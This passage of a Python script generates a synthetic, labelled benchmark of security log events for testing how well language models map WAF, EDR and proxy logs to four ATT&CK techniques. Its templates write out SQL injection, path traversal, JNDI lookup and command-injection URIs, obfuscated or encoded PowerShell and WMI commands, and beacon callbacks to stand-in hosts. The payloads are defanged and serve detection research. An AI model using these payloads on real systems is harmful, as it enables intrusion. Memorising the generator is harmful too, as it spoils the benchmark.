#!/usr/bin/env python3
"""Generate the clean, leakage-controlled synthetic evaluation dataset.

The public JSONL and private label CSV are deliberately separated. Only the
public JSONL is accepted by the LLM inference runner.
"""
from __future__ import annotations

import argparse
import base64
import csv
import hashlib
import json
import random
from collections import Counter, defaultdict
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any, Iterable
from urllib.parse import quote

PACKAGE_ROOT = Path(__file__).resolve().parents[1]
DEFAULT_OUT_DIR = PACKAGE_ROOT / "data"
SEED = 260615
ATTACK_VERSION = "19.1"
PACKAGE_VERSION = (PACKAGE_ROOT / "VERSION").read_text(encoding="utf-8").strip()

TECHNIQUE_INFO: dict[str, dict[str, str]] = {
    "T1059": {"name": "Command and Scripting Interpreter", "tactic": "TA0002", "tactic_name": "Execution"},
    "T1190": {"name": "Exploit Public-Facing Application", "tactic": "TA0001", "tactic_name": "Initial Access"},
    "T1047": {"name": "Windows Management Instrumentation", "tactic": "TA0002", "tactic_name": "Execution"},
    "T1071": {"name": "Application Layer Protocol", "tactic": "TA0011", "tactic_name": "Command and Control"},
}

# Quotas preserve the manuscript's total attack count and obfuscation totals,
# while keeping all four ATT&CK classes at support=900.
TECHNIQUE_OBF_QUOTAS: dict[str, dict[str, int]] = {
    "T1059": {"None": 259, "Easy": 302, "Medium": 162, "Hard": 177},
    "T1190": {"None": 258, "Easy": 303, "Medium": 162, "Hard": 177},
    "T1047": {"None": 258, "Easy": 302, "Medium": 162, "Hard": 178},
    "T1071": {"None": 258, "Easy": 302, "Medium": 162, "Hard": 178},
}

# Source assignments deliberately overlap for three of the four techniques so
# that ATT&CK mapping is not simply a one-to-one source lookup.
TECHNIQUE_SOURCE_QUOTAS: dict[str, dict[str, int]] = {
    "T1059": {"EDR": 600, "WAF": 300},
    "T1190": {"WAF": 600, "Proxy": 300},
    "T1047": {"EDR": 900},
    "T1071": {"Proxy": 600, "EDR": 300},
}

ATTACK_TEMPLATE_SPLIT = {"seen": 630, "unseen": 270}  # per technique
ATTACK_AMBIGUOUS_PER_TECHNIQUE = 90
BENIGN_SOURCE_QUOTAS = {"WAF": 300, "EDR": 600, "Proxy": 300}
BENIGN_SUBTYPE_QUOTAS = {"routine": 600, "near_miss": 600}

FORBIDDEN_PUBLIC_KEYS = {
    "intrusion",
    "technique",
    "tactic",
    "candidate_techniques",
    "obfuscation_level",
    "template_split",
    "is_ambiguous",
    "benign_subtype",
    "rule_covered",
    "gold_evidence",
}


@dataclass(frozen=True)
class RenderedEvent:
    source_subtype: str
    message: str
    normalized: dict[str, Any]
    gold_evidence: list[str]
    template_family: str
    template_variant: int
    secondary_technique: str | None = None
    primary_label_basis: str = "single directly represented ATT&CK behavior"


def sha256_file(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as f:
        for chunk in iter(lambda: f.read(1024 * 1024), b""):
            h.update(chunk)
    return h.hexdigest()


def stable_shuffle(items: list[Any], rng: random.Random) -> list[Any]:
    result = list(items)
    rng.shuffle(result)
    return result


def documentation_ip(rng: random.Random, block: int) -> str:
    prefixes = {0: "192.0.2", 1: "198.51.100", 2: "203.0.113"}
    return f"{prefixes[block % 3]}.{rng.randint(1, 254)}"


def internal_ip(rng: random.Random) -> str:
    return f"10.{rng.randint(1, 40)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}"


def random_case(text: str, rng: random.Random) -> str:
    return "".join(ch.upper() if ch.isalpha() and rng.random() < 0.45 else ch.lower() if ch.isalpha() else ch for ch in text)


def utf16le_b64(text: str) -> str:
    return base64.b64encode(text.encode("utf-16le")).decode("ascii")


def ascii_b64(text: str) -> str:
    return base64.b64encode(text.encode("utf-8")).decode("ascii")


def event_context(index: int, rng: random.Random) -> dict[str, Any]:
    ts = datetime(2026, 5, 1, tzinfo=timezone.utc) + timedelta(seconds=index * 37)
    token = f"A{rng.randrange(16**8):08X}"
    return {
        "timestamp": ts.isoformat().replace("+00:00", "Z"),
        "request_id": f"req-{index:06d}-{token[-4:].lower()}",
        "session_id": f"s-{rng.randrange(10**10):010d}",
        "host": f"ws-{rng.randint(1, 220):03d}",
        "web_host": f"portal-{rng.randint(1, 24):02d}.example.invalid",
        "sensor_waf": f"edge-waf-{rng.randint(1, 4):02d}",
        "sensor_edr": f"edr-sensor-{rng.randint(1, 6):02d}",
        "sensor_proxy": f"proxy-{rng.randint(1, 4):02d}",
        "src_ip": documentation_ip(rng, 1),
        "dst_ip": documentation_ip(rng, 2),
        "internal_ip": internal_ip(rng),
        "user": f"CORP\\user{rng.randint(1, 90):02d}",
        "pid": rng.randint(1200, 64000),
        "ppid": rng.randint(400, 1199),
        "token": token,
        "domain": f"telemetry-{rng.randint(1, 80):02d}.example.invalid",
        "cdn_domain": f"cdn-{rng.randint(1, 40):02d}.example.invalid",
        "bytes_out": rng.randint(8000, 95000),
        "bytes_in": rng.randint(300, 5000),
    }


def render_waf_message(ctx: dict[str, Any], method: str, uri: str, status: int, user_agent: str = "Mozilla/5.0") -> tuple[str, dict[str, Any]]:
    normalized = {
        "method": method,
        "host": ctx["web_host"],
        "uri": uri,
        "status": status,
        "src_ip": ctx["src_ip"],
        "user_agent": user_agent,
        "request_id": ctx["request_id"],
    }
    message = (
        f'ts={ctx["timestamp"]} sensor={ctx["sensor_waf"]} src_ip={ctx["src_ip"]} '
        f'method={method} host={ctx["web_host"]} uri="{uri}" status={status} '
        f'user_agent="{user_agent}" request_id={ctx["request_id"]}'
    )
    return message, normalized


def render_edr_message(
    ctx: dict[str, Any], image: str, command_line: str, parent: str, event_name: str = "process_create"
) -> tuple[str, dict[str, Any]]:
    normalized = {
        "event_name": event_name,
        "host": ctx["host"],
        "user": ctx["user"],
        "parent_image": parent,
        "image": image,
        "command_line": command_line,
        "pid": ctx["pid"],
        "ppid": ctx["ppid"],
    }
    message = (
        f'ts={ctx["timestamp"]} sensor={ctx["sensor_edr"]} event={event_name} host={ctx["host"]} '
        f'user="{ctx["user"]}" parent="{parent}" image="{image}" '
        f'command_line="{command_line}" pid={ctx["pid"]} ppid={ctx["ppid"]}'
    )
    return message, normalized


def render_proxy_message(
    ctx: dict[str, Any], method: str, host: str, uri: str, status: int, user_agent: str, extras: str = ""
) -> tuple[str, dict[str, Any]]:
    normalized = {
        "method": method,
        "host": host,
        "uri": uri,
        "status": status,
        "src_ip": ctx["internal_ip"],
        "dst_ip": ctx["dst_ip"],
        "bytes_out": ctx["bytes_out"],
        "bytes_in": ctx["bytes_in"],
        "user_agent": user_agent,
        "session_id": ctx["session_id"],
    }
    message = (
        f'ts={ctx["timestamp"]} sensor={ctx["sensor_proxy"]} src={ctx["internal_ip"]} dst={ctx["dst_ip"]} '
        f'method={method} host={host} uri="{uri}" status={status} bytes_out={ctx["bytes_out"]} '
        f'bytes_in={ctx["bytes_in"]} user_agent="{user_agent}" session_id={ctx["session_id"]}'
    )
    if extras:
        message += f" {extras}"
        normalized["extras"] = extras
    return message, normalized


def render_t1059(source: str, split: str, obf: str, ambiguous: bool, variant: int, ctx: dict[str, Any], rng: random.Random) -> RenderedEvent:
    safe_script = f"Write-Output 'AUDIT-{ctx['token']}'"
    encoded = utf16le_b64(safe_script)
    secondary = "T1071" if ambiguous else None

    if source == "EDR":
        family = f"t1059_edr_{split}"
        v = variant % 6
        if split == "seen":
            if v == 0:
                cmd = f"powershell.exe -NoProfile -EncodedCommand {encoded}"
                evidence = ["powershell.exe", "-EncodedCommand"]
            elif v == 1:
                cmd = f"powershell.exe -NoProfile -Command IEX \"Write-Output AUDIT-{ctx['token']}\""
                evidence = ["powershell.exe", "IEX"]
            elif v == 2:
                cmd = f"cmd.exe /d /s /c whoami > C:\\ProgramData\\audit-{ctx['token']}.txt"
                evidence = ["cmd.exe", "/c whoami"]
            elif v == 3:
                cmd = f"pwsh.exe -NoProfile -Command \"Write-Output AUDIT-{ctx['token']}\""
                evidence = ["pwsh.exe", "-Command"]
            elif v == 4:
                cmd = f"powershell.exe -nop -w hidden -c \"Write-Output AUDIT-{ctx['token']}\""
                evidence = ["powershell.exe", "-c"]
            else:
                cmd = f"cmd /c echo AUDIT-{ctx['token']} && whoami"
                evidence = ["cmd /c", "whoami"]
        else:
            if v == 0:
                cmd = f"%ComSpec% /d /s /c echo AUDIT-{ctx['token']}"
                evidence = ["%ComSpec%", "/c"]
            elif v == 1:
                cmd = f"p`o`w`e`r`s`h`e`l`l.exe -NoProfile -Command \"Write-Output AUDIT-{ctx['token']}\""
                evidence = ["p`o`w`e`r`s`h`e`l`l.exe", "-Command"]
            elif v == 2:
                cmd = f"powershell.exe -NoProfile -Command \"& ([scriptblock]::Create('Write-Output AUDIT-{ctx['token']}'))\""
                evidence = ["powershell.exe", "[scriptblock]::Create"]
            elif v == 3:
                cmd = f"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe /NoProfile /Command \"Write-Output AUDIT-{ctx['token']}\""
                evidence = ["WindowsPowerShell", "/Command"]
            elif v == 4:
                cmd = f"cmd.exe /q /d /c set X=who^ami&&%X%"
                evidence = ["cmd.exe", "/c"]
            else:
                cmd = f"pwsh -NoLogo -NonInteractive -Command \"$x='AUDIT-{ctx['token']}';Write-Output $x\""
                evidence = ["pwsh", "-Command"]

        if obf == "Easy":
            cmd = random_case(cmd, rng)
        elif obf == "Medium":
            if "powershell" in cmd.lower() or "pwsh" in cmd.lower():
                cmd = cmd.replace(" -Command ", " `-Command ").replace("powershell", "power`shell")
            else:
                cmd = cmd.replace(" /c ", " /d /s /c ")
        elif obf == "Hard":
            if variant % 2 == 0:
                cmd = f"p^o^w^e^r^s^h^e^l^l.exe -e {encoded}"
                evidence = ["p^o^w^e^r^s^h^e^l^l.exe", f"-e {encoded[:16]}"]
            else:
                cmd = f"%ComSpec:~0,3%.exe /d /s /c e^c^h^o AUDIT-{ctx['token']}"
                evidence = ["%ComSpec:~0,3%.exe", "/c"]

        if ambiguous:
            callback = f"https://{ctx['domain']}/api/v3/pixel/{ctx['token'].lower()}"
            cmd += f"; Invoke-WebRequest -UseBasicParsing {callback}"
        # Gold evidence is stored only for data-integrity checks and is never sent to the LLM.
        # Derive it after all transformations so it is always an exact raw-message substring.
        evidence = [cmd[:160]]
        message, normalized = render_edr_message(ctx, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", cmd, "C:\\Windows\\explorer.exe")
        return RenderedEvent(
            "EDR_PROCESS", message, normalized, evidence, family, v, secondary,
            "process-creation event focuses on interpreter execution; network callback is secondary" if ambiguous else "interpreter execution is the focal process action",
        )

    family = f"t1059_waf_{split}"
    v = variant % 5
    if split == "seen":
        payloads = [
            f"/tools/run?cmd=whoami&job={ctx['token']}",
            f"/api/task?command=powershell%20-enc%20{encoded[:28]}&id={ctx['token']}",
            f"/debug/exec?cmd=cmd.exe%20/c%20echo%20{ctx['token']}",
            f"/admin/test?exec=pwsh%20-Command%20Write-Output%20{ctx['token']}",
            f"/cgi/run?command=whoami%20%26%20echo%20{ctx['token']}",
        ]
        uri = payloads[v]
    else:
        payloads = [
            f"/cgi-bin/status?x=%3B%24%7BIFS%7Did%3B%23{ctx['token']}",
            f"/ops/run?x=c%5Em%5Ed.exe%20/c%20echo%20{ctx['token']}",
            f"/api/render?value=%24%28printf%20{ctx['token']}%29",
            f"/service/action?x=%25ComSpec%25%20/d%20/s%20/c%20echo%20{ctx['token']}",
            f"/diag?x=p%256fw%2565rsh%2565ll%2520-Command%2520echo%2520{ctx['token']}",
        ]
        uri = payloads[v]
    if obf == "Easy":
        uri = uri.replace("cmd", "CmD").replace("command", "CoMmAnD")
    elif obf == "Medium":
        uri = uri.replace("/c", "%2fc").replace("whoami", "who%61mi")
    elif obf == "Hard":
        uri = quote(uri, safe="/:?=&%")
        uri = uri.replace("%", "%25", 3)
    if ambiguous:
        # T1190 is only a candidate here because the focal action remains command execution.
        uri += f"&source=/public/plugin/action&id={ctx['token']}"
        secondary = "T1190"
    evidence = [uri.split("?", 1)[1][:80] if "?" in uri else uri]
    message, normalized = render_waf_message(ctx, "GET", uri, 403)
    return RenderedEvent(
        "WAF_HTTP", message, normalized, evidence, family, v, secondary,
        "request parameter directly represents command-interpreter execution; public endpoint exposure is secondary" if ambiguous else "command-interpreter payload is the focal request behavior",
    )


def render_t1190(source: str, split: str, obf: str, ambiguous: bool, variant: int, ctx: dict[str, Any], rng: random.Random) -> RenderedEvent:
    family = f"t1190_{source.lower()}_{split}"
    v = variant % 6
    if split == "seen":
        payloads = [
            f"/index.php?id=1 UNION SELECT email FROM accounts--&r={ctx['token']}",
            f"/download?file=../../../../etc/passwd&ref={ctx['token']}",
            f"/search?q=1%20UNION%20SELECT%20token%20FROM%20sessions&x={ctx['token']}",
            f"/view?path=../conf/app.properties&x={ctx['token']}",
            f"/cgi-bin/diag?arg=%3Bcat%20/etc/passwd%3B%23&x={ctx['token']}",
            f"/login?user=admin%27%20OR%201=1--&x={ctx['token']}",
        ]
    else:
        payloads = [
            f"/render?template=%7B%7B7*7%7D%7D&x={ctx['token']}",
            f"/lookup?name=%24%7Bjndi%3Aldap%3A%2F%2F{ctx['domain']}%2Fa%7D&x={ctx['token']}",
            f"/api/v1/resource/%252e%252e%252f%252e%252e%252fconfig.yml?x={ctx['token']}",
            f"/items?id=1%2F**%2FUNION%2F**%2FSELECT%2F**%2Fname%2F**%2FFROM%2F**%2Fusers&x={ctx['token']}",
            f"/action?expr=%23%7B7*7%7D&x={ctx['token']}",
            f"/public/..%255c..%255cwindows%255cwin.ini?x={ctx['token']}",
        ]
    uri = payloads[v]
    if obf == "Easy":
        uri = random_case(uri, rng)
    elif obf == "Medium":
        uri = uri.replace("UNION", "UN/**/ION").replace("SELECT", "SEL/**/ECT").replace("../", "%2e%2e/")
    elif obf == "Hard":
        uri = uri.replace("%", "%25")
        uri = uri.replace("UNION", "U%4eI%4fN").replace("SELECT", "S%45L%45CT")
    secondary = None
    if ambiguous:
        # The sensor's focal action is exploitation of a public endpoint; the embedded command is secondary.
        sep = "&" if "?" in uri else "?"
        uri += f"{sep}cmd=whoami%20%26%20echo%20{ctx['token']}"
        secondary = "T1059"
    evidence = [uri[:120]]
    if source == "WAF":
        message, normalized = render_waf_message(ctx, "GET", uri, 403, "Mozilla/5.0 audit-client")
        subtype = "WAF_HTTP"
    else:
        message, normalized = render_proxy_message(
            ctx, "GET", ctx["web_host"], uri, 502, "Mozilla/5.0 audit-client", "reverse_proxy=true upstream_reset=true"
        )
        subtype = "PROXY_REVERSE_HTTP"
    return RenderedEvent(
        subtype, message, normalized, evidence, family, v, secondary,
        "public-facing application exploit is the focal sensor event; embedded command is a secondary candidate" if ambiguous else "public-facing application exploit is the focal request behavior",
    )


def render_t1047(source: str, split: str, obf: str, ambiguous: bool, variant: int, ctx: dict[str, Any], rng: random.Random) -> RenderedEvent:
    assert source == "EDR"
    family = f"t1047_edr_{split}"
    v = variant % 6
    child = f"cmd.exe /c echo AUDIT-{ctx['token']}"
    if split == "seen":
        commands = [
            f'wmic.exe process call create "{child}"',
            f'wmic /node:{ctx["host"]} process call create "{child}"',
            f'WMIC.EXE /namespace:\\\\root\\cimv2 process call create "{child}"',
            f'wmic.exe process where name="explorer.exe" call create "{child}"',
            f'wmic process call create "powershell.exe -NoProfile -Command Write-Output AUDIT-{ctx["token"]}"',
            f'wmic.exe /user:{ctx["user"]} process call create "{child}"',
        ]
    else:
        commands = [
            f"powershell.exe -NoProfile -Command \"Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{{CommandLine='{child}'}}\"",
            f"powershell.exe -NoProfile -Command \"Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList '{child}'\"",
            f"pwsh.exe -Command \"$c=New-CimSession -ComputerName {ctx['host']};Invoke-CimMethod -CimSession $c -ClassName Win32_Process -MethodName Create -Arguments @{{CommandLine='{child}'}}\"",
            f"powershell.exe -Command \"([wmiclass]'Win32_Process').Create('{child}')\"",
            f"wmic.exe path Win32_Process call create \"{child}\"",
            f"powershell.exe -Command \"Get-CimClass Win32_Process | Out-Null; Invoke-CimMethod Win32_Process Create @{{CommandLine='{child}'}}\"",
        ]
    cmd = commands[v]
    if obf == "Easy":
        cmd = random_case(cmd, rng)
    elif obf == "Medium":
        cmd = cmd.replace("process call create", "process  call   create").replace("Invoke-CimMethod", "Invoke-`CimMethod")
    elif obf == "Hard":
        if v % 2 == 0:
            cmd = f"w^m^i^c.exe p^r^o^c^e^s^s c^a^l^l c^r^e^a^t^e \"{child}\""
        else:
            encoded = utf16le_b64(f"Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{{CommandLine='{child}'}}")
            cmd = f"powershell.exe -e {encoded}"
    secondary = None
    if ambiguous:
        cmd = cmd.replace(child, f"powershell.exe -NoProfile -Command Write-Output AUDIT-{ctx['token']}")
        secondary = "T1059"
    image = "C:\\Windows\\System32\\wbem\\WMIC.exe" if "wmic" in cmd.lower() or "w^m^i^c" in cmd.lower() else "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    evidence = [cmd[:160]]
    message, normalized = render_edr_message(ctx, image, cmd, "C:\\Windows\\System32\\services.exe")
    return RenderedEvent(
        "EDR_PROCESS", message, normalized, evidence, family, v, secondary,
        "WMI/CIM process-creation method is the focal action; child interpreter is secondary" if ambiguous else "WMI/CIM execution is the focal action",
    )


def render_t1071(source: str, split: str, obf: str, ambiguous: bool, variant: int, ctx: dict[str, Any], rng: random.Random) -> RenderedEvent:
    family = f"t1071_{source.lower()}_{split}"
    v = variant % 6
    callback_id = ctx["token"].lower()
    if source == "Proxy":
        if split == "seen":
            paths = [
                f"/beacon/?id={callback_id}",
                f"/checkin/?host={ctx['host']}&id={callback_id}",
                f"/gate/?sid={ctx['session_id']}",
                f"/sync/?node={ctx['host']}&id={callback_id}",
                f"/beacon/status?id={callback_id}",
                f"/checkin/task?session={ctx['session_id']}",
            ]
            extras = f"periodic=true interval_sec={rng.choice([30,45,60,90])}"
        else:
            paths = [
                f"/api/v3/pixel/{callback_id}?v=1",
                f"/assets/fonts/{callback_id}.woff2?cache=0",
                f"/telemetry/v2/items/{callback_id}",
                f"/content/image/{callback_id}.gif?d={ascii_b64(ctx['host'])}",
                f"/api/customer/preferences/{callback_id}",
                f"/static/js/chunk-{callback_id}.js?etag=0",
            ]
            extras = f"keepalive=true request_count={rng.randint(40, 180)} session_age_sec={rng.randint(1800, 7200)}"
        uri = paths[v]
        if obf == "Easy":
            uri = random_case(uri, rng)
        elif obf == "Medium":
            uri = uri.replace("beacon", "b%65acon").replace("checkin", "check%69n").replace("/", "%2f", 1)
        elif obf == "Hard":
            uri = quote(uri, safe="?=&")
            uri = uri.replace("%", "%25", 4)
            extras = f"keepalive=true transfer_encoding=chunked session_age_sec={rng.randint(3600, 14400)}"
        secondary = "T1190" if ambiguous else None
        if ambiguous:
            uri += ("&" if "?" in uri else "?") + "q=1%20UNION%20SELECT%20version()"
        ua = rng.choice([
            "Mozilla/4.0 (compatible; Win32)",
            "Microsoft-CryptoAPI/10.0",
            "curl/8.5.0",
            "OfficeTelemetry/16.0",
        ])
        message, normalized = render_proxy_message(ctx, "POST", ctx["cdn_domain"], uri, 200, ua, extras)
        evidence = [uri[:100], extras.split(" ")[0]]
        return RenderedEvent(
            "PROXY_HTTP", message, normalized, evidence, family, v, secondary,
            "application-layer callback is the focal network behavior; exploit-like query is secondary" if ambiguous else "periodic application-layer callback is the focal network behavior",
        )

    # EDR representation of application-layer protocol use.
    if split == "seen":
        urls = [
            f"https://{ctx['domain']}/beacon/?id={callback_id}",
            f"https://{ctx['domain']}/checkin/?host={ctx['host']}",
            f"https://{ctx['domain']}/gate/?sid={ctx['session_id']}",
            f"https://{ctx['domain']}/sync/?id={callback_id}",
            f"https://{ctx['domain']}/beacon/status?id={callback_id}",
            f"https://{ctx['domain']}/checkin/task?session={ctx['session_id']}",
        ]
    else:
        urls = [
            f"https://{ctx['domain']}/api/v3/pixel/{callback_id}",
            f"https://{ctx['domain']}/assets/fonts/{callback_id}.woff2",
            f"https://{ctx['domain']}/telemetry/v2/items/{callback_id}",
            f"https://{ctx['domain']}/content/image/{callback_id}.gif",
            f"https://{ctx['domain']}/api/customer/preferences/{callback_id}",
            f"https://{ctx['domain']}/static/js/chunk-{callback_id}.js",
        ]
    url = urls[v]
    cmd = f"powershell.exe -NoProfile -Command \"Invoke-WebRequest -UseBasicParsing '{url}'\"" if v % 2 == 0 else f"curl.exe -sS '{url}'"
    if obf == "Easy":
        cmd = random_case(cmd, rng)
    elif obf == "Medium":
        cmd = cmd.replace("https://", "h" + "ttps://").replace("Invoke-WebRequest", "Invoke-`WebRequest")
    elif obf == "Hard":
        encoded = utf16le_b64(f"Invoke-WebRequest -UseBasicParsing '{url}'")
        cmd = f"powershell.exe -e {encoded}"
    secondary = "T1059" if ambiguous else None
    image = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" if "powershell" in cmd.lower() else "C:\\Windows\\System32\\curl.exe"
    message, normalized = render_edr_message(ctx, image, cmd, "C:\\Windows\\System32\\svchost.exe", "process_network_activity")
    evidence = [cmd[:160]]
    return RenderedEvent(
        "EDR_PROCESS_NETWORK", message, normalized, evidence, family, v, secondary,
        "application-layer callback is the focal network action; command interpreter is secondary" if ambiguous else "application-layer callback is the focal action",
    )


def render_attack(technique: str, source: str, split: str, obf: str, ambiguous: bool, variant: int, ctx: dict[str, Any], rng: random.Random) -> RenderedEvent:
    if technique == "T1059":
        return render_t1059(source, split, obf, ambiguous, variant, ctx, rng)
    if technique == "T1190":
        return render_t1190(source, split, obf, ambiguous, variant, ctx, rng)
    if technique == "T1047":
        return render_t1047(source, split, obf, ambiguous, variant, ctx, rng)
    if technique == "T1071":
        return render_t1071(source, split, obf, ambiguous, variant, ctx, rng)
    raise ValueError(f"Unsupported technique: {technique}")


def render_benign(source: str, subtype: str, variant: int, ctx: dict[str, Any], rng: random.Random) -> RenderedEvent:
    v = variant % 8
    family = f"benign_{source.lower()}_{subtype}"
    if source == "WAF":
        if subtype == "routine":
            uris = [
                f"/assets/app-{ctx['token'].lower()}.js",
                f"/health?request={ctx['request_id']}",
                f"/products/{rng.randint(1000,9999)}?view=summary",
                f"/login?next=/dashboard&request={ctx['token']}",
                f"/api/v1/profile/{rng.randint(1,999)}",
                f"/docs/security-guide?page={rng.randint(1,30)}",
                f"/favicon.ico?v={rng.randint(1,9)}",
                f"/search?q=quarterly+report+{ctx['token']}",
            ]
        else:
            uris = [
                f"/help/union-membership?article={ctx['token']}",
                f"/docs/select-a-plan?ref={ctx['token']}",
                f"/download?file=reports/2026/../2026/q1-{ctx['token']}.pdf",
                f"/training/sql?example=SELECT+name+FROM+catalog&lesson={ctx['token']}",
                f"/support/command-center?ticket={ctx['token']}",
                f"/search?q=1%2B1%3D2+algebra&ref={ctx['token']}",
                f"/kb/etc-passwd-is-not-a-web-file?doc={ctx['token']}",
                f"/events/power-shell-user-group?event={ctx['token']}",
            ]
        uri = uris[v]
        message, normalized = render_waf_message(ctx, "GET", uri, 200)
        return RenderedEvent("WAF_HTTP", message, normalized, [uri], family, v)

    if source == "EDR":
        if subtype == "routine":
            commands = [
                ("C:\\Windows\\System32\\notepad.exe", f"notepad.exe C:\\Users\\Public\\notes-{ctx['token']}.txt", "C:\\Windows\\explorer.exe"),
                ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe Get-Process", "C:\\Windows\\explorer.exe"),
                ("C:\\Windows\\System32\\wbem\\WMIC.exe", "wmic.exe qfe get HotFixID,InstalledOn", "C:\\Windows\\System32\\cmd.exe"),
                ("C:\\Windows\\System32\\whoami.exe", "whoami.exe /groups", "C:\\Windows\\System32\\cmd.exe"),
                ("C:\\Windows\\System32\\ipconfig.exe", "ipconfig.exe /all", "C:\\Windows\\System32\\cmd.exe"),
                ("C:\\Windows\\System32\\schtasks.exe", "schtasks.exe /Query /FO LIST", "C:\\Windows\\System32\\cmd.exe"),
                ("C:\\Windows\\System32\\msiexec.exe", f"msiexec.exe /i C:\\Packages\\approved-{ctx['token']}.msi /qn", "C:\\Windows\\System32\\services.exe"),
                ("C:\\Program Files\\Vendor\\updater.exe", f"updater.exe --check --job {ctx['token']}", "C:\\Windows\\System32\\services.exe"),
            ]
        else:
            safe = utf16le_b64(f"Write-Output 'HEALTH-{ctx['token']}'")
            commands = [
                ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", f"powershell.exe -EncodedCommand {safe}", "C:\\Program Files\\ManagementAgent\\agent.exe"),
                ("C:\\Windows\\System32\\wbem\\WMIC.exe", "wmic.exe process get Name,ProcessId,ExecutablePath", "C:\\Program Files\\Inventory\\collector.exe"),
                ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -NoProfile -Command Get-CimInstance Win32_OperatingSystem", "C:\\Program Files\\Monitoring\\probe.exe"),
                ("C:\\Windows\\System32\\curl.exe", f"curl.exe -I https://status.example.invalid/health?id={ctx['token']}", "C:\\Program Files\\Monitoring\\probe.exe"),
                ("C:\\Windows\\System32\\cmd.exe", f"cmd.exe /c echo HEALTH-{ctx['token']}", "C:\\Program Files\\ManagementAgent\\agent.exe"),
                ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -NoProfile -Command Invoke-WebRequest https://updates.example.invalid/manifest.json -Method Head", "C:\\Program Files\\Vendor\\updater.exe"),
                ("C:\\Windows\\System32\\wbem\\WMIC.exe", "wmic.exe service where startmode='auto' get name,state", "C:\\Program Files\\Inventory\\collector.exe"),
                ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", f"powershell.exe -Command Write-Output 'IEX is a training token {ctx['token']}'", "C:\\Program Files\\Training\\lab.exe"),
            ]
        image, cmd, parent = commands[v]
        message, normalized = render_edr_message(ctx, image, cmd, parent)
        return RenderedEvent("EDR_PROCESS", message, normalized, [cmd[:80]], family, v)

    if subtype == "routine":
        hosts_paths = [
            ("updates.example.invalid", f"/manifest/{ctx['token'].lower()}.json"),
            ("telemetry.example.invalid", f"/v1/metrics/{ctx['host']}"),
            ("cdn.example.invalid", f"/assets/{ctx['token'].lower()}.css"),
            ("time.example.invalid", "/api/time"),
            ("crl.example.invalid", f"/pki/crl/{ctx['token'].lower()}.crl"),
            ("status.example.invalid", f"/health?node={ctx['host']}"),
            ("docs.example.invalid", f"/kb/{rng.randint(1000,9999)}"),
            ("backup.example.invalid", f"/api/v1/status/{ctx['host']}"),
        ]
    else:
        hosts_paths = [
            ("profiles.example.invalid", f"/upload-profile?id={ctx['token']}"),
            ("support.example.invalid", f"/docs/tunnel-configuration?article={ctx['token']}"),
            ("catalog.example.invalid", f"/products/c2-adapter?sku={ctx['token']}"),
            ("training.example.invalid", f"/labs/beacon-basics?lesson={ctx['token']}"),
            ("storage.example.invalid", f"/put-object/help?doc={ctx['token']}"),
            ("docs.example.invalid", f"/api/checkin-policy?article={ctx['token']}"),
            ("portal.example.invalid", f"/sync-calendar?user={ctx['user'].split('\\')[-1]}"),
            ("hr.example.invalid", f"/gate-access-guide?doc={ctx['token']}"),
        ]
    host, uri = hosts_paths[v]
    message, normalized = render_proxy_message(ctx, "GET", host, uri, 200, "Mozilla/5.0", "business_app=true")
    return RenderedEvent("PROXY_HTTP", message, normalized, [uri], family, v)


def expand_counts(counts: dict[str, int]) -> list[str]:
    result: list[str] = []
    for key, count in counts.items():
        result.extend([key] * count)
    return result


def allocate_attack_rows(rng: random.Random) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    for technique in TECHNIQUE_INFO:
        obfs = stable_shuffle(expand_counts(TECHNIQUE_OBF_QUOTAS[technique]), rng)
        sources = stable_shuffle(expand_counts(TECHNIQUE_SOURCE_QUOTAS[technique]), rng)
        splits = stable_shuffle(expand_counts(ATTACK_TEMPLATE_SPLIT), rng)
        ambiguous = stable_shuffle([True] * ATTACK_AMBIGUOUS_PER_TECHNIQUE + [False] * (900 - ATTACK_AMBIGUOUS_PER_TECHNIQUE), rng)
        assert len(obfs) == len(sources) == len(splits) == len(ambiguous) == 900
        for i in range(900):
            rows.append({
                "technique": technique,
                "obfuscation_level": obfs[i],
                "log_source": sources[i],
                "template_split": splits[i],
                "is_ambiguous": ambiguous[i],
                "technique_local_index": i,
            })
    rng.shuffle(rows)
    return rows


def allocate_benign_rows(rng: random.Random) -> list[dict[str, Any]]:
    sources = stable_shuffle(expand_counts(BENIGN_SOURCE_QUOTAS), rng)
    subtypes = stable_shuffle(expand_counts(BENIGN_SUBTYPE_QUOTAS), rng)
    rows = []
    for i, (source, subtype) in enumerate(zip(sources, subtypes, strict=True)):
        rows.append({"log_source": source, "benign_subtype": subtype, "benign_index": i})
    return rows


def canonical_event_text(event: dict[str, Any]) -> str:
    return event.get("message", "")


def write_jsonl(path: Path, rows: Iterable[dict[str, Any]]) -> None:
    with path.open("w", encoding="utf-8") as f:
        for row in rows:
            f.write(json.dumps(row, ensure_ascii=False, sort_keys=True) + "\n")


def stratified_subset(labels: list[dict[str, Any]], n: int, rng: random.Random) -> list[str]:
    """Deterministically select a broadly stratified subset without external libraries."""
    attack = [r for r in labels if int(r["intrusion"]) == 1]
    benign = [r for r in labels if int(r["intrusion"]) == 0]
    attack_target = round(n * 0.75)
    benign_target = n - attack_target

    def sample_groups(rows: list[dict[str, Any]], target: int, keys: tuple[str, ...]) -> list[str]:
        groups: dict[tuple[Any, ...], list[dict[str, Any]]] = defaultdict(list)
        for row in rows:
            groups[tuple(row[k] for k in keys)].append(row)
        for group_rows in groups.values():
            rng.shuffle(group_rows)
        total = len(rows)
        allocations: dict[tuple[Any, ...], int] = {}
